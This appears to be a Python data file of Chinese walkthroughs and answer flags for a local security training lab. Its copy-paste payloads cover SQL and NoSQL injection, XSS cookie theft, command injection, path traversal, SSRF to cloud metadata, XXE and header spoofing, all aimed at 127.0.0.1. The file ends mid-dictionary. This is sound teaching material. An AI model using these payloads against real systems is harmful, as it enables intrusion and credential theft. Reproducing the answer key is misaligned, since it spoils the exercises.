#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""_lab_guides.py — VulnLab 学习模式题解数据（第 31 轮 v1.2.0，内部模块不计入 manifest）。

每个关卡一份分步题解：
  knowledge  知识点
  steps      分步思路（按顺序）
  commands   可直接复制运行的验证命令/载荷
  answers    答案 flag（阶段 1 / 阶段 2 Boss；含说明）
  pitfalls   常见坑

用法（由 vuln_lab.py 的 /guide、/guide/<id>、--guide 读取）：
    python scripts/web/lab/vuln_lab.py --guide
    python scripts/web/lab/vuln_lab.py --guide sqli_union
"""

BASE = "http://127.0.0.1:8899"

GUIDES = {
    # ── SQL 注入 6（两阶段） ────────────────────────────────────────────────
    "sqli_union": {
        "knowledge": "SQL 注入 · UNION SELECT 联合查询回显；ORDER BY 定列数；UNION 两侧列数必须一致。",
        "steps": [
            "加单引号/ORDER BY 1..N 二分：ORDER BY 4 报错 → 共 3 列。",
            "UNION SELECT 1,2,3 看哪几列回显到表格。",
            "把回显列换成子查询读 users.flag 或 secrets.value（name='relic'）。",
            "阶段 2（Boss）：secrets 表还有一条 name='stage2'，用同样的 UNION 把 value 带出来。",
        ],
        "commands": [
            BASE + "/vuln/get?id=1%20ORDER%20BY%204",
            BASE + "/vuln/get?id=1%20UNION%20SELECT%201,username,flag%20FROM%20users",
            BASE + "/vuln/get?id=1%20UNION%20SELECT%201,2,(SELECT%20value%20FROM%20secrets%20WHERE%20name='relic')--",
            BASE + "/vuln/get?id=1%20UNION%20SELECT%201,2,(SELECT%20value%20FROM%20secrets%20WHERE%20name='stage2')--",
        ],
        "answers": [
            "flag{l4b_union_1s_e4sy}（users.admin.flag）",
            "flag{l4b_r3l1c_b0x_2077}（secrets.relic）",
            "阶段 2：flag{s2_sql_boss_box}（secrets.stage2）",
        ],
        "pitfalls": "UNION 前后列数必须都是 3；注释用 `--` 或 `#`，URL 里空格要编码成 %20 或 +。",
    },
    "sqli_err": {
        "knowledge": "报错注入：extractvalue / updatexml 让子查询结果出现在 XPATH 报错里。",
        "steps": [
            "默认 id=1 返回 ok；拼单引号会触发 MySQL 语法报错。",
            "用 extractvalue(1,concat(0x7e,(子查询))) 把查询结果塞进 XPATH 报错。",
            "子查询读 users.flag 或 secrets.value（name='relic'）。",
            "阶段 2：子查询换成 (select value from secrets where name='stage2')。",
        ],
        "commands": [
            BASE + "/vuln/err?id=1%20and%20extractvalue(1,concat(0x7e,(select%20value%20from%20secrets%20where%20name='relic')))",
            BASE + "/vuln/err?id=1%20and%20extractvalue(1,concat(0x7e,(select%20value%20from%20secrets%20where%20name='stage2')))",
        ],
        "answers": [
            "flag{l4b_union_1s_e4sy}（users.admin.flag）",
            "flag{l4b_r3l1c_b0x_2077}（secrets.relic）",
            "阶段 2：flag{s2_sql_boss_box}",
        ],
        "pitfalls": "报错长度被截断到 32 字符；子查询必须返回单行单列，必要时加 LIMIT 1。",
    },
    "sqli_bool": {
        "knowledge": "布尔盲注：页面不返回数据，只返回 OK / FAIL；用条件真假逐位猜。",
        "steps": [
            "确认判据：id=1 返回 OK，id=1 and 1=2 返回 FAIL。",
            "构造条件读字符：substr((select flag from users where username='admin'),1,1)='f'。",
            "写脚本按位二分 ASCII，把 users.flag 整串问出来。",
            "阶段 2：把子查询换成 (select value from secrets where name='stage2') 继续布尔盲问。",
        ],
        "commands": [
            BASE + "/vuln/bool?id=1%20and%201=1",
            BASE + "/vuln/bool?id=1%20and%201=2",
            BASE + "/vuln/bool?id=1%20and%20substr((select%20value%20from%20secrets%20where%20name='stage2'),1,4)='flag'",
        ],
        "answers": [
            "flag{l4b_union_1s_e4sy} / flag{l4b_bool_bl1nd_0k} / flag{l4b_t1me_bl1nd_0k}（users.flag）",
            "阶段 2：flag{s2_sql_boss_box}",
        ],
        "pitfalls": "注释里没有 OK/FAIL 干扰词；真值返回 OK、假值返回 FAIL。不要用耗时当判据。",
    },
    "sqli_time": {
        "knowledge": "时间盲注：通过响应是否延迟判断条件真假；sleep() 必须和条件绑定。",
        "steps": [
            "先用 id=1 and sleep(2) 看延迟（约 2 秒）。",
            "用 id=1 and 1=2 and sleep(2) 确认条件假时立即返回。",
            "把条件换成 substr(...)='x'，逐位二分猜 flag。",
            "阶段 2：盲猜 secrets 表 name='stage2' 的 value。",
        ],
        "commands": [
            BASE + "/vuln/time?id=1%20and%20sleep(2)",
            BASE + "/vuln/time?id=1%20and%20substr((select%20flag%20from%20users%20where%20username='admin'),1,1)='f'%20and%20sleep(2)",
        ],
        "answers": [
            "flag{l4b_union_1s_e4sy} / flag{l4b_bool_bl1nd_0k} / flag{l4b_t1me_bl1nd_0k}（users.flag）",
            "阶段 2：flag{s2_sql_boss_box}",
        ],
        "pitfalls": "sleep 秒数过小会被网络抖动淹没，建议 1~3 秒并多测几次取中位数。",
    },
    "sqli_post": {
        "knowledge": "POST 表单注入：注入点在请求体表单字段，不在 URL。",
        "steps": [
            "POST 表单 id=1 正常返回一行用户记录。",
            "在 id 字段里拼 UNION SELECT 查 secrets 表。",
            "阶段 2：读 name='stage2' 拿 Boss flag。",
        ],
        "commands": [
            "curl -s -X POST --data 'id=1' " + BASE + "/vuln/post",
            "curl -s -X POST --data-urlencode \"id=1 union select 1,2,(select value from secrets where name='stage2') --\" " + BASE + "/vuln/post",
        ],
        "answers": [
            "flag{l4b_union_1s_e4sy}（users.admin.flag，可用 UNION 带出）",
            "阶段 2：flag{s2_sql_boss_box}",
        ],
        "pitfalls": "POST 表单要带 Content-Type: application/x-www-form-urlencoded；用 --data-urlencode 避免空格/引号被截断。",
    },
    "sqli_json": {
        "knowledge": "JSON 体注入 / NoSQL 绕过：后端把 JSON 字段直接拼 SQL，或接受 Mongo 操作符。",
        "steps": [
            "先正常 POST {\"username\":\"admin\"} 看返回 login=true、rows=1。",
            "SQL 注入：username 填 ' union select (select value from secrets where name='relic') -- 。",
            "阶段 2：子查询换成 name='stage2'，从响应 row 字段读结果。",
            "NoSQL 绕过：username 传 {\"$ne\":null} 或字符串 \"$ne\"。",
        ],
        "commands": [
            "curl -s -X POST -H 'Content-Type: application/json' --data '{\"username\":\"admin\"}' " + BASE + "/vuln/json",
            "curl -s -X POST -H 'Content-Type: application/json' --data '{\"username\":\"'\\'' union select (select value from secrets where name='\\''stage2'\\'') -- \"}' " + BASE + "/vuln/json",
            "curl -s -X POST -H 'Content-Type: application/json' --data '{\"username\":{\"$ne\":null}}' " + BASE + "/vuln/json",
        ],
        "answers": [
            "flag{l4b_r3l1c_b0x_2077}（secrets.relic）",
            "阶段 2：flag{s2_sql_boss_box}",
        ],
        "pitfalls": "JSON 里的引号要转义；SQL 注释 `--` 后面需要空格或换行。",
    },
    # ── 注入与绕过 8（阶段 2 有独立 Boss flag） ─────────────────────────────
    "nosql": {
        "knowledge": "NoSQL 注入：用 $ne / $gt / $regex 等操作符替换字符串值绕过登录判断。",
        "steps": [
            "正常登录：/vuln/nosql?user=admin&pass=admin123 才能 login=true。",
            "阶段 1 绕过：user[$ne]=1 或 user[$regex]=^admin 让 login=true（无 flag，证明绕过）。",
            "阶段 2（Boss）：换成 $regex 操作符，响应会多出隐藏抽屉 drawer 字段。",
        ],
        "commands": [
            BASE + "/vuln/nosql?user[$ne]=1",
            BASE + "/vuln/nosql?user[$regex]=^admin",
        ],
        "answers": ["阶段 1：login=true（无 flag，漏洞验证）", "阶段 2：flag{s2_nosql_regex_drawer}"],
        "pitfalls": "URL 里的 $ [ ] 需要被接受；用 curl 时加 -g 或手动编码 %24 %5B %5D。",
    },
    "xss": {
        "knowledge": "反射型 XSS：用户输入未经转义直接回显到 HTML。",
        "steps": [
            "q=hi 看页面原样回显。",
            "阶段 1：q=<script>alert(1)</script> 验证脚本被原样输出。",
            "阶段 2（Boss）：payload 里出现 document.cookie（模拟管理员 Cookie 被偷），响应注释里给 flag。",
        ],
        "commands": [
            BASE + "/vuln/xss?q=%3Cscript%3Ealert(1)%3C/script%3E",
            BASE + "/vuln/xss?q=%3Cscript%3Edocument.cookie%3C/script%3E",
        ],
        "answers": ["阶段 1：脚本原样回显（无 flag，漏洞验证）", "阶段 2：flag{s2_xss_cookie_heist}"],
        "pitfalls": "真实环境 XSS 需要浏览器执行；本靶场为本地模拟，payload 里出现 document.cookie 即触发。",
    },
    "cmd": {
        "knowledge": "命令注入：用户输入被拼进 shell 命令，用 ; | && $() 拼接额外命令。",
        "steps": [
            "host=127.0.0.1;id 看模拟回显 uid=33(www-data)。",
            "阶段 1：用 ;id 或 |id 证明命令被拼接执行（无 flag）。",
            "阶段 2（Boss）：host 拼 ;cat /flag 读老板的保险箱。",
        ],
        "commands": [
            BASE + "/vuln/cmd?host=127.0.0.1%3Bid",
            BASE + "/vuln/cmd?host=127.0.0.1%3Bcat%20/flag",
        ],
        "answers": ["阶段 1：uid=33(www-data) 回显（无 flag，漏洞验证）", "阶段 2：flag{s2_cmd_cat_flag}"],
        "pitfalls": "URL 里的空格、分号要编码；本靶场不真执行命令，只做模拟回显。",
    },
    "path": {
        "knowledge": "路径穿越：file 参数未过滤 ../，可以跳出 Web 目录读系统文件。",
        "steps": [
            "file=readme.txt 正常读说明文件。",
            "file=../../etc/passwd 看到 root:x:0:0。",
            "阶段 2（Boss）：file=../../flag 读根目录保险箱。",
        ],
        "commands": [
            BASE + "/vuln/path?file=..%2F..%2Fetc%2Fpasswd",
            BASE + "/vuln/path?file=..%2F..%2Fflag",
        ],
        "answers": ["阶段 1：root:x:0:0 回显（无 flag，漏洞验证）", "阶段 2：flag{s2_path_root_flag}"],
        "pitfalls": "/ 要写成 %2F 或直接保留；只穿一次不够就多 ../ 几层。",
    },
    "ssrf": {
        "knowledge": "SSRF：服务器代替你请求 URL，可探测内网/云元数据 169.254.169.254。",
        "steps": [
            "url=http://example.com/ 正常取网页。",
            "阶段 1：url=http://169.254.169.254/latest/meta-data/ 返回 ami-id。",
            "阶段 2（Boss）：改访问 /latest/user-data 或 IAM security-credentials 拿 flag。",
        ],
        "commands": [
            BASE + "/vuln/ssrf?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fmeta-data%2F",
            BASE + "/vuln/ssrf?url=http%3A%2F%2F169.254.169.254%2Flatest%2Fuser-data",
        ],
        "answers": ["阶段 1：ami-id / instance-id 回显（无 flag，漏洞验证）", "阶段 2：flag{s2_ssrf_iam_creds}"],
        "pitfalls": "URL 必须整体编码；file:// 也能模拟读本地文件。",
    },
    "ssti": {
        "knowledge": "模板注入 SSTI：用户输入被当模板表达式执行（{{ }}）。",
        "steps": [
            "name=guest 正常显示 Hello guest。",
            "name={{7*7}} 看到 Hello 49 → 模板被执行。",
            "阶段 2（Boss）：name={{flag}} 直接读全局变量。",
        ],
        "commands": [
            BASE + "/vuln/ssti?name=%7B%7B7*7%7D%7D",
            BASE + "/vuln/ssti?name=%7B%7Bflag%7D%7D",
        ],
        "answers": ["阶段 1：49 回显（无 flag，漏洞验证）", "阶段 2：flag{s2_ssti_global_flag}"],
        "pitfalls": "{{ }} 里的空格可写可不写；花括号要 URL 编码为 %7B %7D。",
    },
    "crlf": {
        "knowledge": "CRLF 注入：通过 %0d%0a（回车换行）在响应头里注入新头或拆分响应。",
        "steps": [
            "next=/ 正常返回 302 跳转链接。",
            "阶段 1：next=/%0d%0aX-Injected:%20W7XK，响应头多出 X-Injected: W7XK。",
            "阶段 2（Boss）：注入 X-Boss 头（如 /%0d%0aX-Boss: 1），响应额外返回 X-Stage2。",
        ],
        "commands": [
            "curl -si '" + BASE + "/vuln/crlf?next=%2F%250d%250aX-Injected%3A%20W7XK'",
            "curl -si '" + BASE + "/vuln/crlf?next=%2F%0d%0aX-Boss%3A%201'",
        ],
        "answers": ["阶段 1：响应头 X-Injected: W7XK（无 flag，漏洞验证）", "阶段 2：响应头 X-Stage2: flag{s2_crlf_boss_header}"],
        "pitfalls": "注意 %250d 是双重编码；用 -i 看响应头，别让 curl 自动跟随 302 丢掉头。",
    },
    "xxe": {
        "knowledge": "XXE：XML 外部实体（<!ENTITY ... SYSTEM \"file:///...\">）读取服务器文件。",
        "steps": [
            "POST 普通 XML <r>hello</r> 看解析器正常回显。",
            "声明外部实体指向 file:///etc/passwd，在 <r>&x;</r> 引用它。",
            "阶段 2（Boss）：把目标改成 file:///flag。",
        ],
        "commands": [
            "curl -s -X POST -H 'Content-Type: application/xml' --data '<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><r>&x;</r>' " + BASE + "/vuln/xxe",
            "curl -s -X POST -H 'Content-Type: application/xml' --data '<?xml version=\"1.0\"?><!DOCTYPE r [<!ENTITY x SYSTEM \"file:///flag\">]><r>&x;</r>' " + BASE + "/vuln/xxe",
        ],
        "answers": ["阶段 1：root:x:0:0 回显（无 flag，漏洞验证）", "阶段 2：flag{s2_xxe_root_flag}"],
        "pitfalls": "Content-Type 要是 application/xml；XML 声明和 DOCTYPE 顺序不能乱。",
    },
    # ── 信息泄露 7 ─────────────────────────────────────────────────────────
    "robots": {
        "knowledge": "robots.txt 是给爬虫的「禁止访问清单」，常泄漏隐藏路径。",
        "steps": ["请求 /robots.txt。", "看 Disallow 后面的路径 /easy/hidden-admin。", "直接访问该路径拿 flag。"],
        "commands": [BASE + "/robots.txt", BASE + "/easy/hidden-admin"],
        "answers": ["flag{robots_txt_is_easy}"],
        "pitfalls": "robots.txt 只是君子协定，不会阻止人访问。",
    },
    "headers": {
        "knowledge": "HTTP 响应头可能携带额外信息（X-Flag 等自定义头）。",
        "steps": ["curl -i 或浏览器开发者工具 Network 看响应头。", "找 X-Flag 头的值。"],
        "commands": ["curl -si " + BASE + "/easy/headers"],
        "answers": ["flag{look_at_headers}"],
        "pitfalls": "只看页面正文会错过，要加 -i 看响应头。",
    },
    "comment": {
        "knowledge": "HTML 注释 <!-- ... --> 会原样发到浏览器，右键查看源代码可见。",
        "steps": ["打开 /easy/comment。", "查看网页源代码（Ctrl+U）。", "搜索 <!-- 注释内容。"],
        "commands": ["curl -s " + BASE + "/easy/comment"],
        "answers": ["flag{html_comment_hidden}"],
        "pitfalls": "浏览器页面上看不到注释，必须在源代码里找。",
    },
    "source": {
        "knowledge": "源码泄露：通过 URL 参数（如 ?source=1）暴露后端源码/注释。",
        "steps": ["打开 /easy/source 看提示。", "加上 ?source=1。", "读返回源码里的 $flag 注释。"],
        "commands": [BASE + "/easy/source?source=1"],
        "answers": ["flag{source_leak}"],
        "pitfalls": "参数名和值都要和提示一致：source=1。",
    },
    "backup": {
        "knowledge": "备份文件泄露：程序员忘删的 .bak/.txt/.zip 可能留在 Web 目录。",
        "steps": ["按提示猜备份文件名。", "访问 /easy/backup.txt。"],
        "commands": [BASE + "/easy/backup.txt"],
        "answers": ["flag{backup_file_leak}"],
        "pitfalls": "常见备份后缀：.bak .old .zip .txt；本关是 backup.txt。",
    },
    "js": {
        "knowledge": "前端 JS 文件对所有访客可见，可能硬编码密钥或 flag。",
        "steps": ["打开 /easy/js 看引用的 <script src>。", "访问 /easy/app.js。", "找 secret 变量。"],
        "commands": [BASE + "/easy/js", BASE + "/easy/app.js"],
        "answers": ["flag{js_file_leak}"],
        "pitfalls": "别只看首页 HTML，要去请求 JS 文件本身。",
    },
    "api": {
        "knowledge": "API 调试参数（debug=1）可能返回多余字段。",
        "steps": ["请求 /easy/api/user 看默认 JSON。", "加 ?debug=1。", "看返回里的 flag 字段。"],
        "commands": [BASE + "/easy/api/user", BASE + "/easy/api/user?debug=1"],
        "answers": ["flag{api_json_debug}"],
        "pitfalls": "默认响应里没有 debug/flag 字段，必须加参数。",
    },
    # ── 逻辑与权限 7 ───────────────────────────────────────────────────────
    "cookie": {
        "knowledge": "Cookie 是客户端可改的键值；服务端若直接信任它就会越权。",
        "steps": ["curl -i /easy/cookie 看 Set-Cookie: admin=0。", "带上 Cookie: admin=1 重发请求。"],
        "commands": ["curl -si " + BASE + "/easy/cookie", "curl -si -H 'Cookie: admin=1' " + BASE + "/easy/cookie"],
        "answers": ["flag{cookie_admin_1}"],
        "pitfalls": "请求头格式是 Cookie: admin=1（不是 Set-Cookie）。",
    },
    "idor": {
        "knowledge": "IDOR 越权：只校验登录、不校验资源归属，改 id 就能看别人数据。",
        "steps": ["看 /easy/idor?uid=1 是普通用户。", "把 uid 改成 0（管理员）。"],
        "commands": [BASE + "/easy/idor?uid=1", BASE + "/easy/idor?uid=0"],
        "answers": ["flag{idor_uid_0}"],
        "pitfalls": "uid 从 1 改成 0（不是 -1 或 admin）。",
    },
    "waf": {
        "knowledge": "WAF 大小写/编码绕过：过滤规则区分大小写时换大小写可绕过。",
        "steps": ["q=flag 被 WAF 拦截。", "改成大写 q=FLAG 再试。"],
        "commands": [BASE + "/easy/waf?q=flag", BASE + "/easy/waf?q=FLAG"],
        "answers": ["flag{case_bypass_waf}"],
        "pitfalls": "不要照抄提示里的小写 flag；输入大写 FLAG。",
    },
    "params": {
        "knowledge": "伪造请求头：信任 X-Forwarded-For 等客户端可写的头会导致权限绕过。",
        "steps": ["直接请求 /easy/params 被拒。", "加请求头 X-Forwarded-For: 127.0.0.1。"],
        "commands": ["curl -si -H 'X-Forwarded-For: 127.0.0.1' " + BASE + "/easy/params"],
        "answers": ["flag{header_spoof_local}"],
        "pitfalls": "请求头键名和值要完全一致：X-Forwarded-For: 127.0.0.1。",
    },
    "ua": {
        "knowledge": "User-Agent 可伪造；按 UA 做访问控制不可靠。",
        "steps": ["默认 UA 访问 /easy/ua 被拒。", "把 User-Agent 改成包含 CTFbot 的字符串。"],
        "commands": ["curl -si -A 'CTFbot/1.0' " + BASE + "/easy/ua"],
        "answers": ["flag{user_agent_check}"],
        "pitfalls": "UA 里要包含大小写完全一致的 CTFbot。",
    },
    "method": {
        "knowledge": "HTTP 请求方法：GET 被拒时换 POST（或反之）可能命中未受控路由。",
        "steps": ["GET /easy/method 提示换方法。", "用 POST 请求同一路径。"],
        "commands": ["curl -s -X POST " + BASE + "/easy/method"],
        "answers": ["flag{try_post_method}"],
        "pitfalls": "用 -X POST；不要漏掉路径。",
    },
    "redirect": {
        "knowledge": "302 跳转：Location 指向最终有 flag 的页面。",
        "steps": ["请求 /easy/redirect 看 302 Location: /easy/final-flag。", "跟随跳转（curl -L）或直接访问 /easy/final-flag。"],
        "commands": ["curl -sL " + BASE + "/easy/redirect"],
        "answers": ["flag{follow_redirect}"],
        "pitfalls": "curl 默认不跟随跳转，要加 -L 或手动访问 Location。",
    },
    # ── 编码与弱口令 6 ─────────────────────────────────────────────────────
    "base64": {
        "knowledge": "Base64 只是一种编码，不是加密；末尾常有 = 补位。",
        "steps": ["复制 /easy/base64 页面上的长字符串。", "用 base64 解码得到 flag。"],
        "commands": ["python -c \"import base64;print(base64.b64decode('ZmxhZ3tiYXNlNjRfaXNfZWFzeX0=').decode())\""],
        "answers": ["flag{base64_is_easy}"],
        "pitfalls": "别把末尾的 = 漏掉；URL 传参时 + / = 需编码。",
    },
    "rot13": {
        "knowledge": "ROT13：每个字母在字母表中后移 13 位，自反（解两次还原）。",
        "steps": ["拿页面上的 synt{...}。", "用 ROT13 解码（codecs.decode(s, 'rot13')）。"],
        "commands": ["python -c \"import codecs;print(codecs.decode('synt{ebg13_vf_rnfl}','rot13'))\""],
        "answers": ["flag{rot13_is_easy}"],
        "pitfalls": "ROT13 只移动英文字母，数字和符号不变。",
    },
    "urlencode": {
        "knowledge": "URL 编码（percent-encoding）：%XX 表示一个字节的十六进制。",
        "steps": ["复制页面上的 %66%6c... 字符串。", "URL 解码（urllib.parse.unquote）。"],
        "commands": ["python -c \"import urllib.parse;print(urllib.parse.unquote('flag%7Burl_encode_is_easy%7D'))\""],
        "answers": ["flag{url_encode_is_easy}"],
        "pitfalls": "%7B 是 {，%7D 是 }；不要只解一部分。",
    },
    "hex": {
        "knowledge": "Hex 编码：每两个十六进制字符对应一个字节。",
        "steps": ["复制页面上的十六进制串。", "用 bytes.fromhex 解码。"],
        "commands": ["python -c \"print(bytes.fromhex('666c61677b6865785f656e636f64655f69735f656173797d').decode())\""],
        "answers": ["flag{hex_encode_is_easy}"],
        "pitfalls": "66 6c 61 67 就是 flag；串必须是偶数长度。",
    },
    "md5": {
        "knowledge": "MD5 是哈希不是加密；弱口令的哈希可以被彩虹表/字典秒查。",
        "steps": ["页面给出 5f4dcc3b5aa765d61d8327deb882cf99。", "认出它是最常见弱口令 password 的 MD5。", "加 ?pass=password 验证。"],
        "commands": ["python -c \"import hashlib;print(hashlib.md5(b'password').hexdigest())\"", BASE + "/easy/md5?pass=password"],
        "answers": ["flag{md5_is_password}"],
        "pitfalls": "明文是 password（全小写），不是 123456。",
    },
    "weakpass": {
        "knowledge": "弱口令：管理员使用 123456 / admin123 这类字典常见密码。",
        "steps": ["打开 /easy/weakpass 看登录表单。", "试 ?pass=123456（或 admin123）。"],
        "commands": [BASE + "/easy/weakpass?pass=123456"],
        "answers": ["flag{weak_password_admin}"],
        "pitfalls": "参数名是 pass；123456 和 admin123 都能登录。",
    },
    # ── 第 45 轮（v1.11.0）：靶场新篇试点 · Reverse 5 关 ───────────────────────
    "rev_xor_gate": {
        "knowledge": "单字节异或：密文每个字节都和同一把 0–255 的钥匙异或；已知明文前缀可以反推钥匙。",
        "steps": [
            "下载 gate.py，看 DATA 是 hex 字节串、XOR_KEY 是单字节。",
            "已知 flag 以 f 开头：key = DATA[0] ^ ord('f') = 0x5A。",
            "把 DATA 每个字节异或 key 还原明文，得到完整 flag。",
        ],
        "commands": [
            BASE + "/challenge/rev_xor_gate",
            BASE + "/lab/file/rev_xor_gate/gate.py",
            "python -c \"h='DATA_HEX';b=bytes.fromhex(h);k=b[0]^ord('f');print(bytes(x^k for x in b).decode())\"",
        ],
        "answers": ["flag{x0r_g4t3_ok}"],
        "pitfalls": "异或钥匙是单字节 0x5A；别把 hex 直接当 ASCII 读。",
    },
    "rev_pyc_whisper": {
        "knowledge": ".pyc 头部前 16 字节是元数据，后面是 marshal 序列化的 code object；常量表里常藏关键字符串。",
        "steps": [
            "下载 checker.pyc，先看文件头魔数与字节码版本。",
            "跳过前 16 字节，用 marshal.loads 读取 code object，递归查看 co_consts。",
            "找到 base64 常量 cHljX3doMXNwM3Jfb2s=，解码得到 pyc_wh1sp3r_ok。",
            "按 flag{pyc_wh1sp3r_ok} 提交。",
        ],
        "commands": [
            BASE + "/challenge/rev_pyc_whisper",
            BASE + "/lab/file/rev_pyc_whisper/checker.pyc",
            "python -c \"import marshal,types;d=open('checker.pyc','rb').read();c=marshal.loads(d[16:]);print(c.co_consts)\"",
            "python -c \"import base64;print(base64.b64decode('cHljX3doMXNwM3Jfb2s=').decode())\"",
        ],
        "answers": ["flag{pyc_wh1sp3r_ok}"],
        "pitfalls": "不要直接 strings 看到 flag 就提交，这里只有 base64 常量；.pyc 版本要匹配当前 Python。",
    },
    "rev_rc4_notebook": {
        "knowledge": "RC4 是对称流密码：同一 key 做两次得到原文；脚本里 KEY 和算法都给了。",
        "steps": [
            "下载 notebook.py 和 cipher.txt，看 KEY=b'amber'、CIPHER_HEX 是密文 hex。",
            "rc4(KEY, data) 就是加密也是解密：把密文字节再跑一次 rc4。",
            "输出即 flag。",
        ],
        "commands": [
            BASE + "/challenge/rev_rc4_notebook",
            "python -c \"import sys;sys.path.insert(0,'.');from notebook import rc4,KEY,CIPHER_HEX;print(rc4(KEY,bytes.fromhex(CIPHER_HEX)).decode())\"",
        ],
        "answers": ["flag{rc4_n0teb00k}"],
        "pitfalls": "RC4 的 KSA/PRGA 下标是 0–255 循环；不要用在线工具乱换 key 编码。",
    },
    "rev_maze_key": {
        "knowledge": "迷宫题先画图/BFS 找从 S 到 E 的方向序列；脚本用路径字节异或解密 SECRET。",
        "steps": [
            "下载 maze.py，读 MAZE：7×7，S 在 (1,1)，E 在 (5,5)。",
            "沿第一行向右 4 步到最右通路，再向下 4 步到 E：路径 RRRRDDDD。",
            "运行 python maze.py RRRRDDDD，脚本用路径异或 SECRET 打印 flag。",
        ],
        "commands": [
            BASE + "/challenge/rev_maze_key",
            "python maze.py RRRRDDDD",
        ],
        "answers": ["flag{m4z3_p4th_0k}"],
        "pitfalls": "方向大小写不敏感但撞墙就失败；R=右 D=下（U/D/L/R）。",
    },
    "rev_base64_loop": {
        "knowledge": "编码套娃：先倒序再 Base64；逆过程是 Base64 解码再反转字符串。",
        "steps": [
            "下载 layer.py，读 encode(s)：base64.b64encode(s[::-1])。",
            "把 TARGET 做 base64 解码，再把结果倒过来。",
            "得到 l4y3r_by_l4y3r，按 flag{l4y3r_by_l4y3r} 提交。",
        ],
        "commands": [
            BASE + "/challenge/rev_base64_loop",
            "python -c \"import base64;print(base64.b64decode('cjN5NGxfeWJfcjN5NGw=').decode()[::-1])\"",
        ],
        "answers": ["flag{l4y3r_by_l4y3r}"],
        "pitfalls": "顺序别搞反：先解 Base64 再反转，不是先反转 TARGET。",
    },
    # ── 第 45 轮（v1.11.0）：靶场新篇试点 · Misc 5 关 ──────────────────────────
    "misc_png_tail": {
        "knowledge": "PNG 以 IEND 块结束；IEND 之后追加的数据会被图片查看器忽略，但文件扫描能看到。",
        "steps": [
            "下载 photo.png，确认前 8 字节是 PNG 魔数。",
            "找 IEND 块之后的内容（misc_eof_scan 或直接读文件末尾）。",
            "尾巴里是 png_t4il_s3cr3t，按 flag{png_t4il_s3cr3t} 提交。",
        ],
        "commands": [
            BASE + "/challenge/misc_png_tail",
            "python -c \"d=open('photo.png','rb').read();print(d[d.rindex(b'IEND')+8:])\"",
        ],
        "answers": ["flag{png_t4il_s3cr3t}"],
        "pitfalls": "尾附在 IEND 的 8 字节（length+type+crc）之后；不要只看 IDAT。",
    },
    "misc_zero_width": {
        "knowledge": "零宽字符隐写：U+200B 当 0、U+200C 当 1，按 8 位一组转 ASCII。",
        "steps": [
            "下载 notice.txt，肉眼看是普通通知，但字符数明显偏多。",
            "用 misc_whitespace_stego.py --file notice.txt --mode decode。",
            "解出 zero_w1dth_0k，按 flag{zero_w1dth_0k} 提交。",
        ],
        "commands": [
            BASE + "/challenge/misc_zero_width",
            "python scripts/misc/whitespace_stego.py --file notice.txt --mode decode --json",
        ],
        "answers": ["flag{zero_w1dth_0k}"],
        "pitfalls": "零宽字符肉眼不可见，必须用脚本或十六进制查看；别把它们当空格删掉。",
    },
    "misc_brainfuck": {
        "knowledge": "Brainfuck 八符号语言：+/- 改当前格、<> 移指针、[] 循环、. 输出。",
        "steps": [
            "下载 spell.bf，确认只由 + - < > [ ] . , 组成。",
            "用 misc_brainfuck.py --file spell.bf 运行。",
            "输出 brainfuck_0k，按 flag{brainfuck_0k} 提交。",
        ],
        "commands": [
            BASE + "/challenge/misc_brainfuck",
            "python scripts/misc/brainfuck.py --file spell.bf",
        ],
        "answers": ["flag{brainfuck_0k}"],
        "pitfalls": "直接拿眼睛读 BF 很痛苦，交给解释器；注意步数上限。",
    },
    "misc_morse_audio": {
        "knowledge": "音频摩斯：短音=点，长音=划，字母间有间隔；常用 80ms 点长。",
        "steps": [
            "下载 radio.wav，用 misc_morse_audio.py --file radio.wav 解码。",
            "得到字母串 MORSE0K。",
            "按提示转小写：flag{morse0k}。",
        ],
        "commands": [
            BASE + "/challenge/misc_morse_audio",
            "python scripts/misc/morse_audio.py --file radio.wav --json",
        ],
        "answers": ["flag{morse0k}"],
        "pitfalls": "解码结果是大写字母+数字，提交 flag 时里面要小写。",
    },
    "misc_zip_note": {
        "knowledge": "ZIP 文件除了文件内容，还有每个条目的注释和整个压缩包的 comment 字段。",
        "steps": [
            "下载 secret.zip，先解压看 readme.txt（只有一句提示）。",
            "用 zipfile.ZipFile('secret.zip').comment 读取压缩包注释。",
            "得到 zip_c0mm3nt_0k，按 flag{zip_c0mm3nt_0k} 提交。",
        ],
        "commands": [
            BASE + "/challenge/misc_zip_note",
            "python -c \"import zipfile;print(zipfile.ZipFile('secret.zip').comment.decode())\"",
        ],
        "answers": ["flag{zip_c0mm3nt_0k}"],
        "pitfalls": "别只解压文件；注释字段不在 readme.txt 里。",
    },
}

# 第 32 轮（v1.3.0）：原 33 颗 flag → 归属关卡（第 45 轮新增 10 颗 → 共 43 颗）（flag 提交校验用；从原 vuln_lab 迁移来避免答案字面量重复）
FLAG_OWNERS = {
    "flag{l4b_union_1s_e4sy}": "sqli_union",
    "flag{l4b_bool_bl1nd_0k}": "sqli_bool",
    "flag{l4b_t1me_bl1nd_0k}": "sqli_time",
    "flag{l4b_r3l1c_b0x_2077}": "sqli_err",
    "flag{s2_sql_boss_box}": "sqli_post",
    "flag{s2_nosql_regex_drawer}": "nosql",
    "flag{s2_xss_cookie_heist}": "xss",
    "flag{s2_cmd_cat_flag}": "cmd",
    "flag{s2_path_root_flag}": "path",
    "flag{s2_ssrf_iam_creds}": "ssrf",
    "flag{s2_ssti_global_flag}": "ssti",
    "flag{s2_crlf_boss_header}": "crlf",
    "flag{s2_xxe_root_flag}": "xxe",
    "flag{robots_txt_is_easy}": "robots",
    "flag{look_at_headers}": "headers",
    "flag{html_comment_hidden}": "comment",
    "flag{source_leak}": "source",
    "flag{backup_file_leak}": "backup",
    "flag{js_file_leak}": "js",
    "flag{api_json_debug}": "api",
    "flag{cookie_admin_1}": "cookie",
    "flag{idor_uid_0}": "idor",
    "flag{case_bypass_waf}": "waf",
    "flag{header_spoof_local}": "params",
    "flag{user_agent_check}": "ua",
    "flag{try_post_method}": "method",
    "flag{follow_redirect}": "redirect",
    "flag{base64_is_easy}": "base64",
    "flag{rot13_is_easy}": "rot13",
    "flag{url_encode_is_easy}": "urlencode",
    "flag{hex_encode_is_easy}": "hex",
    "flag{md5_is_password}": "md5",
    "flag{weak_password_admin}": "weakpass",
    # 第 45 轮（v1.11.0）：靶场新篇试点 10 颗 flag
    "flag{x0r_g4t3_ok}": "rev_xor_gate",
